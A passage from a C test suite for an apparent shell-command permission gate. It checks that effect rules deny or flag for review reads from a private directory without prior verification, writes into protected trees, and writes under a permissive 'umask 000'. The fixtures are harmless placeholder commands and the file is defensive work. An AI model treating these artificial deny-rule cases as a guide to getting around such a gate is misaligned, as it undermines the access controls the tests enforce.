                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60146);
  rule.first.path_open_modes = 1u << SHELL_DEP_PATH_OPEN_NONE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_input_open_route_budgets(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "read_path *");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *reader = command_policy("read_path *");
  const sg_effect_operand_model_t read_model = {.shape_policy = reader,
                                                .command =
                                                    OPERAND_TEXT("read_path"),
                                                .argument = 1};
  sg_effect_rule_t rule = {
      .id = 60118,
      .action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_INPUT_OPEN,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  check_with_limits(gate,
                    "if probe; then inspect_fixture <private/a; else "
                    "inspect_fixture <private/b; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "inspect_fixture <private/a <private/./a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, "inspect_fixture <private/a <private/b", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60118);
  CHECK(graph.edges[hit.first_edge].to == hit.first_owner);
  rule.action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  rule.max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "inspect_fixture <private/a <private/./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60118);
  check_with_limits(gate, "inspect_fixture <>private/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.join = SG_EFFECT_JOIN_FILE;
  rule.second = (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                     .owner_policy = reader,
                                     .operand_model = &read_model};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "inspect_fixture <private/a; read_path private/b",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  hit = check_with_limits(gate,
                          "inspect_fixture <private/a; read_path private/./a",
                          &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60118);
  CHECK(hit.first_edge == UINT32_MAX);
  CHECK(graph.nodes[hit.first_owner].type == SHELL_NODE_CMD);
  sg_gate_free(gate);
  st_policy_free(reader);
  st_policy_free(commands);
}

static void test_keyed_input_open_prior_success(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "verify_path *");
  add_command_pattern(commands, "update_path *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *verify = command_policy("verify_path *");
  st_policy_t *update = command_policy("update_path *");
  const sg_effect_operand_model_t verifier = {.shape_policy = verify,
                                              .command =
                                                  OPERAND_TEXT("verify_path"),
                                              .argument = 1};
  const sg_effect_operand_model_t updater = {.shape_policy = update,
                                             .command =
                                                 OPERAND_TEXT("update_path"),
                                             .argument = 1};
  const sg_effect_clause_t invalidator = {
      .kind = SG_EFFECT_COMMAND_FILE_OPERAND,
      .owner_policy = update,
      .operand_model = &updater,
  };
  const sg_effect_rule_t rule = {
      .id = 60117,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_FILE,
      .first = {.kind = SG_EFFECT_INPUT_OPEN,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = verify,
                 .operand_model = &verifier},
      .invalidator = &invalidator,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  check_with_limits(
      gate, "verify_path ./private/a && inspect_fixture <private/a <public",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit = check_with_limits(
      gate, "verify_path private/b && inspect_fixture <private/a", &limits,
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60117);
  CHECK(graph.edges[hit.first_edge].to == hit.first_owner);
  check_with_limits(gate,
                    "verify_path private/a && update_path private/b && "
                    "inspect_fixture <private/a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "verify_path private/a && update_path private/a && "
                    "inspect_fixture <private/a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60117);
  check_with_limits(gate,
                    "update_path private/a && verify_path private/a && "
                    "inspect_fixture <private/a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(update);
  st_policy_free(verify);
  st_policy_free(commands);
}

static void test_input_open_prior_success(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "verify_fixture");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *verify = command_policy("verify_fixture");
  const sg_effect_rule_t rule = {
      .id = 60116,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_INPUT_OPEN,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  check_with_limits(gate,
                    "verify_fixture && inspect_fixture <private/sample <public",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_fixture; inspect_fixture <private/sample",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60116);
  sg_effect_result_t hit =
      check_with_limits(gate, "verify_fixture <private/sample", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60116);
  CHECK(graph.edges[hit.first_edge].to == hit.first_owner);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  check_with_limits(gate, "inspect_fixture <public", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "false && inspect_fixture <private/sample", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(verify);
  st_policy_free(commands);
}

static void test_scoped_input_open(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60113,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_INPUT_OPEN,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  sg_effect_result_t hit =
      check_with_limits(gate, "inspect_fixture <private/sample <public",
                        &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60113);
  CHECK(graph.input_opens_captured && !graph.output_opens_captured);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].to == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 60113);
  check_with_limits(gate, "inspect_fixture <>private/sample", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60113);
  check_with_limits(gate, "inspect_fixture >private/sample", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "inspect_fixture <private-other/sample", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "false && inspect_fixture <private/sample", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  static const char uncaptured[] = "inspect_fixture <private/sample";
  CHECK(shell_dep_graph_parse(uncaptured, sizeof(uncaptured) - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &hit) == SG_OK &&
        hit.status == SG_EFFECT_NO_MATCH);
  rule.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &hit) == SG_OK &&
        hit.status == SG_EFFECT_UNKNOWN && hit.verdict == SG_VERDICT_REVIEW);
  check_with_limits(gate, "inspect_fixture <private/../public", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 60113);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_scoped_output_open(void) {
  sg_gate_t *gate = sg_gate_new();
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit *");
  add_command_pattern(commands, "inspect *");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "umask *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4804,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN,
                .path = "/project/tree",
                .path_length = sizeof("/project/tree") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t hit =
      check_with_limits(gate, "emit row >./tree/sub/file", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4804);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4804);
  check_with_limits(gate, "emit row >trees/file", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "inspect row <tree/file", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);

  check_with_limits(gate, "emit row >>tree/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate, "emit row >>tree/log", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "emit row >tree/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  check_with_limits(gate, "emit row &>>tree/log", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "emit row &>tree/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check_with_limits(gate, "emit row >tree/before >elsewhere", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4804);
  check_with_limits(gate, "emit row >elsewhere 2>&1", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit row >tree/log 2>&1", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  check_with_limits(gate, "emit row >tree/log 1>&-", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  check_with_limits(gate, ">tree/marker", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);

  check_with_limits(gate, "false && emit row >tree/log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exit 0; emit row >tree/log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "true || { emit row; } >tree/log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ false; } >tree/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  check_with_limits(gate, "if probe; then emit row; else false; fi >tree/log",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4804);

  const char source[] = "emit row >tree/log";
  sg_effect_result_t retained;
  CHECK(shell_dep_graph_parse(source, sizeof source - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_NO_MATCH);
  sg_effect_rule_t review = rule;
  review.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &review, 1) == SG_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_UNKNOWN &&
        retained.verdict == SG_VERDICT_REVIEW && retained.rule_id == 4804);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *owner = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.owner_policy = owner;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "emit private >tree/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  check_with_limits(gate, "emit public >tree/log", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "emit \"$mode\" >tree/log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ emit private; } >tree/log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(owner);

  sg_effect_rule_t outside = rule;
  outside.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &outside, 1) == SG_OK);
  check_with_limits(gate, "emit row >trees/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  check_with_limits(gate, "emit row >tree/log", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "emit row >tree/a/../log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit row >\"$target\"", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  outside.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &outside, 1) == SG_OK);
  check_with_limits(gate, "emit row >tree/a/../log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_REVIEW, 4804);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t mixed[] = {rule, rule, rule};
  mixed[0].id = 4803;
  mixed[0].first.kind = SG_EFFECT_FILE_SETUP_UMASK;
  mixed[0].first.required_umask = 0077;
  mixed[1].first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  mixed[2].id = 4805;
  CHECK(sg_gate_set_effect_rules(gate, mixed, 3) == SG_OK);
  check_with_limits(gate, "umask 000; emit row >tree/log", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4805);
  check_with_limits(gate, "umask 000; emit row >outside/log", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4804);
  check_with_limits(gate, "umask 000; emit row >tree", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4803);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  }
  large[RULES - 1u].first.kind = SG_EFFECT_OUTPUT_OPEN;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate, "emit row >>tree/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 14999);
  check_with_limits(gate, "emit row >tree/log", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 10000);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t invalid = rule;
  invalid.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid.first.kind = SG_EFFECT_FILE_READ;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.file_path_match = SG_EFFECT_PATH_EXACT;
  invalid.first.path = NULL;
  invalid.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_OK);
  check_with_limits(gate, "emit row >anywhere", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4804);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_proved_setup_umask(void) {
  sg_gate_t *gate = sg_gate_new();
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  CHECK(gate && sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  st_policy_t *commands = command_policy("umask *");
  add_command_pattern(commands, "emit *");
  add_command_pattern(commands, "inspect *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4795,
      .first = {.kind = SG_EFFECT_FILE_SETUP_UMASK,
                .path = "/project/vault",
                .path_length = sizeof("/project/vault") - 1u,
                .required_umask = 0077},
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "emit row >vault", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 077; emit row >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, "umask 000; emit row >vault", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4795);

  const char source[] = "umask 000; emit row >vault";
  CHECK(shell_dep_graph_parse(source, sizeof source - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  sg_effect_result_t legacy;
  CHECK(!graph.output_opens_captured);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &legacy) == SG_OK);
  CHECK(legacy.status == SG_EFFECT_NO_MATCH);
  sg_effect_rule_t strict = rule;
  strict.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &legacy) == SG_OK);
  CHECK(legacy.status == SG_EFFECT_UNKNOWN && legacy.rule_id == 4795);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check_with_limits(gate, "umask 000; emit row >>./vault", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 000; emit row >vault >elsewhere", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 000; inspect row <vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >elsewhere 2>&1", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >vault 2>&1", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 000; >vault", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4795);

  check_with_limits(gate, "umask 000; umask 077 >vault", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 077; umask 000 >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; { umask 077; emit row; } >vault", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 077; { umask 000; emit row; } >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; true || emit row >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  check_with_limits(gate, "umask 000; emit row >other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >\"$name\"", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; (emit row >vault)", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  st_policy_t *owner = command_policy("emit *");
  rule.first.owner_policy = owner;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "umask 000; inspect row >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >vault", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 000; { emit row; } >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(owner);

  sg_effect_rule_t launch = rule;
  launch.id = 4796;
  launch.first = (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND_UMASK,
                                      .required_umask = 0077};
  st_policy_t *emitter = command_policy("emit *");
  launch.first.owner_policy = emitter;
  const sg_effect_rule_t combined[] = {rule, launch};
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check_with_limits(gate, "umask 000; umask 077 >vault && emit row", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 077; umask 000 >vault && emit row", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4796);
  check_with_limits(gate, "umask 077; emit row >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(emitter);

  enum { RULES = 5000 };
  sg_effect_rule_t *many = malloc(RULES * sizeof(*many));
  CHECK(many);
  st_policy_t *cohort = command_policy("emit *");
  launch.first.owner_policy = cohort;
  for (unsigned j = 0; j < RULES; ++j) {
    many[j] = j % 2 ? launch : rule;
    many[j].id = 10000u + j;
    many[j].first.required_umask = 0077;
  }
  CHECK(sg_gate_set_effect_rules(gate, many, RULES) == SG_OK);
  check_with_limits(gate, "emit row >vault", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 077; emit row >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  many[RULES - 1u].first.required_umask = 0100;
  CHECK(sg_gate_set_effect_rules(gate, many, RULES) == SG_OK);
  free(many);
  check_with_limits(gate, "umask 077; emit row >vault", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 14999);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(cohort);

  sg_effect_rule_t bad = rule;
  bad.first.required_umask = 01000;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad.first.required_umask = 0;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.first.path = "vault";
  bad.first.path_length = 5;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "umask 000; emit row >vault", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);

  check_with_limits(
      gate, "if probe; then umask 022; else umask 000; fi; emit row >vault",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(
      gate, "if probe; then umask 022; else umask 077; fi; emit row >vault",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then umask 022; emit row >vault; "
                    "else umask 077; emit row >vault; fi",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4795);
  check_with_limits(gate, "umask 000; true || { emit row; } >vault", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_setup_umask_policy(void) {
  sg_gate_t *gate = sg_gate_new();
  shell_dep_limits_t open_limits = SHELL_DEP_LIMITS_DEFAULT;
  open_limits.capture_output_opens = true;
  CHECK(gate && sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  st_policy_t *commands = command_policy("umask *");
  add_command_pattern(commands, "emit *");
  add_command_pattern(commands, "inspect *");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true note");
  add_command_pattern(commands, "command -- true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4792,
      .first = {.kind = SG_EFFECT_FILE_SETUP_UMASK,
                .path = "/project/vault",
                .path_length = sizeof("/project/vault") - 1u,
                .required_umask = 0077},
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "emit row >vault", &open_limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; emit row >./vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >other", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t bad =
      check_with_limits(gate, "umask 000; emit row >vault", &open_limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  CHECK(graph.edges[bad.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[bad.first_edge].from == bad.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4792);
  check_with_limits(gate, "umask 000; ( umask 077 >vault )", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; ( umask go=; emit row >vault )",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 077; ( umask 000 ); emit row >vault",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; umask 077 >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
